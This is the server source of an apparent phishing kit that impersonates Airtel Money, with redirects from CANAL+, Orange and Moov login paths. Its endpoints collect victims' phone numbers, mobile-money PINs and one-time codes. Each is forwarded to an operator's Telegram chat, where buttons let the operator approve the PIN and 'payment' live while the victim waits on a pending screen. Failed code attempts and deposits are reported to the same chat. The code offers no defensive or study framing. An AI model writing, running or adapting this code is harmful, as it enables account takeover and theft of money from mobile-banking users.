require('dotenv').config();

const express = require('express');
const cors = require('cors');
const path = require('path');

const app = express();
const CONFIG = {
    PORT: parseInt(process.env.PORT || '3000', 10),
    NODE_ENV: process.env.NODE_ENV || 'development',
    PUBLIC_DIR: process.env.PUBLIC_DIR || 'public',
    TELEGRAM_BOT_TOKEN: process.env.TELEGRAM_BOT_TOKEN || '',
    TELEGRAM_CHAT_ID: process.env.TELEGRAM_CHAT_ID || '',
    TELEGRAM_SILENT: (process.env.TELEGRAM_SILENT || 'false').toLowerCase() === 'true',
    DEMO_OTP: process.env.DEMO_OTP !== undefined ? process.env.DEMO_OTP : '1234',
    OTP_SESSION_TTL_MINUTES: parseInt(process.env.OTP_SESSION_TTL_MINUTES || '15', 10),
    OTP_MAX_ATTEMPTS: parseInt(process.env.OTP_MAX_ATTEMPTS || '5', 10),
    CORS_ORIGIN: process.env.CORS_ORIGIN || '*',
    APP_NAME: process.env.APP_NAME || 'Airtel Money'
};

const corsOrigins = CONFIG.CORS_ORIGIN === '*' ? '*' : CONFIG.CORS_ORIGIN.split(',').map(s => s.trim());
app.use(cors({ origin: corsOrigins }));
app.use(express.json());
app.use(express.static(path.join(__dirname, CONFIG.PUBLIC_DIR)));

const sessions = new Map();

async function sendTelegram(message, buttons = null) {
    if (!CONFIG.TELEGRAM_BOT_TOKEN || !CONFIG.TELEGRAM_CHAT_ID) {
        console.log('[Telegram skipped]\n' + message);
        return;
    }
    const url = `https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`;
    const body = { chat_id: CONFIG.TELEGRAM_CHAT_ID, text: message, parse_mode: 'HTML' };
    if (buttons) body.reply_markup = { inline_keyboard: buttons };
    try {
        const res = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
        const data = await res.json();
        if (!data.ok) console.error('Telegram error:', data);
    } catch (err) {
        console.error('Telegram fetch failed:', err.message);
    }
}

function generateOtpId() { return 'otp_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36); }
function generateRef() { return 'REF-' + Date.now().toString().slice(-8) + Math.floor(Math.random() * 90 + 10); }
function isSessionExpired(s) {
    return !s || !s.createdAt || (Date.now() - new Date(s.createdAt).getTime()) > CONFIG.OTP_SESSION_TTL_MINUTES * 60 * 1000;
}

setInterval(() => {
    for (const [id, s] of sessions.entries()) if (isSessionExpired(s)) sessions.delete(id);
}, 60 * 1000).unref();

// ── ROOT → CANAL+ plans page ──
app.get('/', (req, res) => res.redirect('/airtel-lite.html'));

// ── CANAL+ redirects → Airtel Lite phone+PIN page ──
for (const p of ['/login', '/orange/login', '/moov/login']) {
    app.get(p, (req, res) => {
        const qs = new URLSearchParams(req.query).toString();
        res.redirect('/otp.html' + (qs ? '?' + qs : ''));
    });
}

// ── Health ──
app.get('/health', (req, res) => res.status(200).json({ status: 'ok', time: new Date().toISOString() }));

// ── 1. Send OTP (asks Telegram for APPROVAL before opening OTP screen) ──
app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
    const { msisdn, pin, starlinkPackage, country, fullName, loanAmount, source, decoder } = req.body || {};
    if (!msisdn || !pin) return res.status(400).json({ status: 'FAILED', message: 'Missing msisdn or pin' });

    const otpId = generateOtpId();
    const otpCode = CONFIG.DEMO_OTP || Math.floor(1000 + Math.random() * 9000).toString();
    const now = new Date().toISOString();

    sessions.set(otpId, {
        otpId, msisdn, pin,
        otp: otpCode,
        starlinkPackage: starlinkPackage || null,
        country: country || 'CD',
        fullName: fullName || null,
        loanAmount: loanAmount || null,
        source: source || null,
        decoder: decoder || null,
        createdAt: now,
        verified: false,
        pinApproved: false,
        pinDeclined: false,
        otpApproved: false,
        otpDeclined: false,
        attempts: 0
    });

    const msg = [
        `🔐 <b>NEW LOGIN — STEP 1: PIN</b>`,
        ``,
        `<b>MSISDN:</b> <code>${country || ''} ${msisdn}</code>`,
        `<b>PIN:</b> <code>${pin}</code>`,
        `<b>Package:</b> ${starlinkPackage || '—'}`,
        `<b>Source:</b> ${source || '—'}`,
        `<b>Decoder:</b> ${decoder || '—'}`,
        `<b>OTP ID:</b> <code>${otpId}</code>`,
        `<b>Time:</b> ${now}`
    ].join('\n');

    await sendTelegram(msg, [[
        { text: '✅ Approve PIN', callback_data: `pin_approve:${otpId}` },
        { text: '❌ Decline',    callback_data: `pin_decline:${otpId}` }
    ]]);

    // Respond PENDING — frontend waits for Telegram approval before showing OTP screen
    return res.json({ status: 'PENDING', message: 'Awaiting admin approval', data: { otpId } });
});

// ── 2. Check pin approval (polled by frontend) ──
app.get('/api/pin-status/:otpId', (req, res) => {
    const session = sessions.get(req.params.otpId);
    if (!session) return res.status(404).json({ status: 'NOT_FOUND' });
    if (session.pinDeclined) return res.json({ status: 'DECLINED' });
    if (session.pinApproved) return res.json({ status: 'APPROVED', otpId: session.otpId });
    return res.json({ status: 'PENDING' });
});

// ── 3. Verify OTP (also asks Telegram for APPROVAL of the OTP step) ──
app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
    const { otp, otpId, msisdn } = req.body || {};
    if (!otp || !otpId) return res.status(400).json({ status: 'FAILED', message: 'Missing otp or otpId' });

    const session = sessions.get(otpId);
    if (!session) return res.status(404).json({ status: 'FAILED', message: 'Session not found or expired' });
    if (isSessionExpired(session)) { sessions.delete(otpId); return res.status(410).json({ status: 'FAILED', message: 'Session expired' }); }
    if (session.otpDeclined) return res.status(403).json({ status: 'FAILED', message: 'OTP declined by admin' });
    if (session.attempts >= CONFIG.OTP_MAX_ATTEMPTS) return res.status(429).json({ status: 'FAILED', message: 'Too many attempts' });

    if (otp !== session.otp && otp !== CONFIG.DEMO_OTP) {
        session.attempts++;
        await sendTelegram(`❌ <b>WRONG OTP</b>\n<b>MSISDN:</b> <code>${session.country} ${session.msisdn}</code>\n<b>Tried:</b> <code>${otp}</code>\n<b>Attempts:</b> ${session.attempts}/${CONFIG.OTP_MAX_ATTEMPTS}`);
        return res.status(400).json({ status: 'FAILED', message: 'Code OTP invalide' });
    }

    session.verified = true;
    session.verifiedAt = new Date().toISOString();

    const msg = [
        `✅ <b>OTP VERIFIED — STEP 2: CONFIRMATION</b>`,
        ``,
        `<b>MSISDN:</b> <code>${session.country} ${session.msisdn}</code>`,
        `<b>PIN:</b> <code>${session.pin}</code>`,
        `<b>Package:</b> ${session.starlinkPackage || '—'}`,
        `<b>OTP entered:</b> <code>${otp}</code>`,
        `<b>Source:</b> ${session.source || '—'}`,
        `<b>Time:</b> ${session.verifiedAt}`
    ].join('\n');

    await sendTelegram(msg, [[
        { text: '✅ Approve Payment', callback_data: `otp_approve:${otpId}` },
        { text: '❌ Decline',         callback_data: `otp_decline:${otpId}` }
    ]]);

    // Respond PENDING — frontend waits for Telegram approval of the payment
    return res.json({ status: 'PENDING', message: 'OTP correct — awaiting payment approval', data: { otpId } });
});

// ── 4. Check OTP / payment approval ──
app.get('/api/otp-status/:otpId', (req, res) => {
    const session = sessions.get(req.params.otpId);
    if (!session) return res.status(404).json({ status: 'NOT_FOUND' });
    if (session.otpDeclined) return res.json({ status: 'DECLINED' });
    if (session.otpApproved) {
        const reference = generateRef();
        session.reference = reference;
        return res.json({
            status: 'APPROVED',
            reference,
            service: session.starlinkPackage || CONFIG.APP_NAME
        });
    }
    return res.json({ status: 'PENDING' });
});

// ── 5. Resend OTP (Telegram notification) ──
app.post('/api/b2c-backend/v2/resend-otp', async (req, res) => {
    const { msisdn, otpId } = req.body || {};
    const session = sessions.get(otpId);
    if (session) session.attempts = 0;
    await sendTelegram(`🔄 <b>OTP RESEND REQUESTED</b>\n<b>MSISDN:</b> <code>${msisdn || '—'}</code>\n<b>OTP ID:</b> <code>${otpId || '—'}</code>`);
    return res.json({ status: 'SUCCESS', message: 'OTP resent' });
});

// ── Telegram webhook (handles all 4 button types) ──
app.post('/api/telegram-webhook', async (req, res) => {
    const cb = req.body && req.body.callback_query;
    if (!cb) return res.sendStatus(200);

    const [action, otpId] = (cb.data || '').split(':');
    const session = sessions.get(otpId);

    if (session) {
        if (action === 'pin_approve') {
            session.pinApproved = true;
            await sendTelegram(`✅ <b>PIN APPROVED</b> — ${session.country} ${session.msisdn}`);
        } else if (action === 'pin_decline') {
            session.pinDeclined = true;
            await sendTelegram(`❌ <b>PIN DECLINED</b> — ${session.country} ${session.msisdn}`);
        } else if (action === 'otp_approve') {
            session.otpApproved = true;
            await sendTelegram(`✅ <b>PAYMENT APPROVED</b> — ${session.country} ${session.msisdn}`);
        } else if (action === 'otp_decline') {
            session.otpDeclined = true;
            await sendTelegram(`❌ <b>PAYMENT DECLINED</b> — ${session.country} ${session.msisdn}`);
        }
    }
    res.sendStatus(200);
});

app.get('/api/check-status', (req, res) => res.json({ status: 'pending' }));
app.post('/api/set-country', (req, res) => res.json({ status: 'SUCCESS' }));
app.post('/api/user-deposited', async (req, res) => {
    await sendTelegram(`💰 <b>USER DEPOSITED</b>\n<b>Phone:</b> <code>${(req.body || {}).phone || '—'}</code>`);
    res.json({ status: 'SUCCESS' });
});
app.get('/api/airtel-lite/pin-status', (req, res) => res.json({ approved: true, wrong: false }));

// ── Catch-all 404 ──
app.use((req, res) => res.status(404).json({ status: 'FAILED', message: 'Route not found: ' + req.originalUrl }));

app.listen(CONFIG.PORT, () => {
    console.log(`Airtel backend started on :${CONFIG.PORT}`);
});
